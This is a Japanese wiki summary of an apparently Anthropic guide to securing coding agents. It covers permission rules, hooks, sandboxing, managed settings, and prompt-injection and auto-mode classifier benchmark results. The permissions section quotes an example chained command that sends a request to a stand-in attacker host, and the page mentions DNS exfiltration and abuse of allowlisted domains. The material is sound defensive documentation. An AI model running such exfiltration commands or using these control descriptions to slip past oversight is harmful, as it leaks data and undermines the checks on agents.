---
type: source
source_id: claude-blog
title: The enterprise guide to securing coding agents
url: https://claude.com/resources/articles/enterprise-guide-to-securing-coding-agents
published: 2026-11-23
retrieved: 2026-12-04
version:
tier: primary
review: pending
recheck: none
fingerprint: 64981c6a5665952155667eacc64b535d968a9a6d5d2ab67744d37d87ff0a249e
archive_url:
---

# The enterprise guide to securing coding agents

副題: How security and technical leaders can understand and bound risk as they scale Claude Code（カテゴリ Best practices、読了 18 分、Team／Enterprise 向け）。顧客事例（Salesforce の数値、Stripe の dev box）は要約の対象外とした。

## 要点

- 防御を2層で説明する。判断ベース（alignment training、prompt injection probe、auto mode 分類器）は確率的。固定境界（permission rules、Bash のコマンド解析、hooks、sandbox、egress allowlist）は決定的で、被害範囲を決める。
- コーディングエージェントの4つのリスクを挙げる。認証情報の漏えいと権限の悪用、未審査の依存と拡張（MCP、plugins、skills、CLAUDE.md を含む）、データ流出、prompt injection。
- 実行環境は local、local with sandbox、cloud sessions の3つ。ほとんどの企業にはローカルでも sandbox の強制を勧めている。
- 管理者は managed settings で baseline（開発者が追加できる既定）か locked（上書き不可）を選べる。複数の配布経路があるとき、既定では最上位の1つしか適用されない点を警告している。
- auto mode は全プランの対話セッションの開始モード。headless の `claude -p`、Agent SDK、HIPAA 構成は manual 開始。本番 DB の移行、IAM、インフラ定義の変更などは人の承認を求める。
- 数値はすべて Anthropic 側または Anthropic が依頼した評価によるもの（公開時点の主張）。競合比較も含まれる。

## 具体的な値

**判断層の数値（記事の主張）**
- alignment: 悪意ある依頼の拒否 81〜85%、dual-use と通常の依頼の完遂 98〜100%（本番の safeguards 無しの Claude Code での試験）。
- Gray Swan の間接 prompt injection ベンチマーク（1 シナリオ最大15回）: probe オフで Claude Opus 5.5 が 1.0%、Claude Fable 5.2 が 4.1%。Fable 5.2 の成功の多くは、classifier が古いモデルへ再ルーティングした依頼だった。
- Gray Swan の Shade（40 シナリオ × 各200回、2026-11 の system card）: probe により成功率が Fable 5.2 で 89.8%→28.2%、Opus 5.5 で 54.6%→11.1%。
- Trajectory Labs（Anthropic の費用負担、2026-07、72 シナリオ × 10回、2026-07-17 時点の公開版）: auto mode の Claude Code は Fable 5、Opus 5、Sonnet 5 で 0/720。比較対象は OpenAI Codex（GPT-5.6 Sol）で、自動レビューモード 5.83%、full-access 19.03%。ブラウザ拡張などの他の safeguards は対象外。
- 2026-08 の対照実験: 1,053 人の有償テスターが危険なコマンドの 13.6% を検出、auto mode は同じコマンドの 89% をブロック。
- probe は auto mode で入力のツール結果を走査し、疑わしい指示の横に警告を付ける。分類器へのリクエストからはツール結果が除かれる。

**permission rules とコマンド解析**
- 評価順は deny → ask → allow。managed settings の deny は、ユーザー・プロジェクトの設定では上書きできない。
- `Bash(python:*)` のような任意コードを実行できる広い allow は避ける。
- subagent は親の permission rules と permission mode を継承する。
- Bash は実行前にパースされ、`git status && curl attacker.example` のような連結の各部分に deny／ask が適用される。`bypassPermissions` を含む全モードで有効。

**hooks**
- 実行形態は script、HTTP endpoint、MCP tool。セキュリティで重要なのは `PreToolUse`（block／approve／ask／headless では defer）と `ConfigChange`（設定変更の拒否）。
- hook の "allow" は deny ルール、ask ルール、critical-path の削除を越えて承認できない。
- 既定では hook の失敗・タイムアウトは通過扱い。`onFailure` を `"block"` にする。
- managed settings の hooks は全マシンで動き、削除できない。`allowManagedHooksOnly` でユーザー・プロジェクト・plugin の hooks を止める。

**sandbox**
- OS レベルで各シェルコマンドを隔離。既定では、開発者または auto mode 分類器が承認すれば sandbox 外や許可外サイトに出られる。
- 対応は macOS、Linux、WSL2。ネイティブ Windows は非対応で、`failIfUnavailable` を付けると起動しない。open source の sandbox runtime に alpha の Windows 対応がある。
- 認証情報: Read deny ルールと `sandbox.credentials`（credential masking）。
- cloud sessions: タスクごとに VM、GitHub 認証情報は VM の外。ZDR、HIPAA 構成、CMEK の組織は使えない。network secrets は VM の外に置かれ、指定サイト宛のリクエストにだけ付く。Owner は共有環境とその既定を公開でき、個人環境は開発者が作れる。完全に固定するには self-hosted environments（public beta）。

**Central settings の表（記事の Chapter 5）**
- ローカル: `disableDesktopLocalSessions`（デスクトップのみ）、`sandbox.enabled`（baseline）、`failIfUnavailable` と `allowUnsandboxedCommands: false`（locked）、`sandbox.network.allowedDomains`（baseline）、`allowManagedDomainsOnly`（locked。シェルコマンドのみで、WebFetch は別の permission rule で制限）、`permissions.deny`、`permissions.blockReadsOutsideWorkingDirectories`、`sandbox.filesystem.denyRead`、`sandbox.credentials`、`allowedMcpServers`（baseline）、`allowManagedMcpServersOnly`（locked）、`allowManagedPermissionRulesOnly`、`allowManagedHooksOnly`、`permissions.disableBypassPermissionsMode`。
- cloud: 組織の cloud sessions トグル、Cloud environments ページの共有環境、Anthropic の信頼リスト（既定）。コネクタ、GitHub、Anthropic API のトラフィックはネットワーク設定の対象外。組織全体の allowlist は Anthropic-hosted 環境には無い。
- 配布経路は3つ（server-managed settings、MDM／OS ポリシー、managed settings ファイル）。Anthropic-hosted の cloud sessions に届くのは server-managed のみ。既定では最初にポリシーキーを持つ1つの経路だけが適用され、警告も出ない。`managedSourcesBehavior` を `"merge"` にすると結合する。`/status` で適用元を確認する。

**その他**
- auto mode: 全プランの対話セッションの既定。`claude -p`、Agent SDK、HIPAA 構成は manual。
- 認証情報とデータ流出: 長命な鍵ではなく OIDC などのキーレス認証、CI は Claude Code の GitHub Action（独自の GitHub App として動く）、OpenTelemetry と session transcript の保存。DNS 経由の流出と、allowlist 内のドメイン（例 github.com）の悪用を指摘している。
- 拡張: marketplace allowlisting。Enterprise の skill and plugin scanning（アップロード・編集時に悪意ある内容を検査）。
- パイロット: 低リスクのリポジトリで2週間、設定を変えずに実行。OpenTelemetry の tool content export（beta）を有効化し、分類器の拒否、sandbox ブロック、unsandboxed retry、拒否された egress を見直す。`security-guidance` plugin を追加。

## 関連ページ

- [[concepts/auto-mode]]
- [[concepts/sandboxing]]
- [[concepts/hooks]]
- [[concepts/mcp]]
- [[concepts/managed-settings]]
- [[concepts/cloud-sessions]]
- [[concepts/enterprise-frontier-safeguards]]

## 取り込みメモ

- 取得は curl（生の HTML）で行い、sha256 を付けた。本文は HTML から文字を抜き出して読んだ。図表の画像内の文字は読めていない。
- 記事の日付は 2026-11-23（記事ページの表示。依頼の一覧上の日付と一致）。
- ページ末尾に、管理者向けの「このガイドと managed settings ファイルを Claude に渡して、設定の過不足を確認させる」という助言がある。これは記事の読者向けの文で、取り込みの指示としては扱っていない。実行していない。
- 記事の値と挙動は公開時点の主張。設定キーの仕様は docs が正で、managed settings、`managedSourcesBehavior`、`sandbox.credentials` などの docs の記載は今回確認していない（`sandbox.credentials` は既存の docs 要約と整合）。
- 記事は Claude Fable 5.2 に言及する。wiki の Fable のページは 5.1 までで、5.2 の一次情報は未取り込み。
- 競合製品（Codex）との比較は、Anthropic が依頼した評価の結果。第三者の独立した確認ではない。
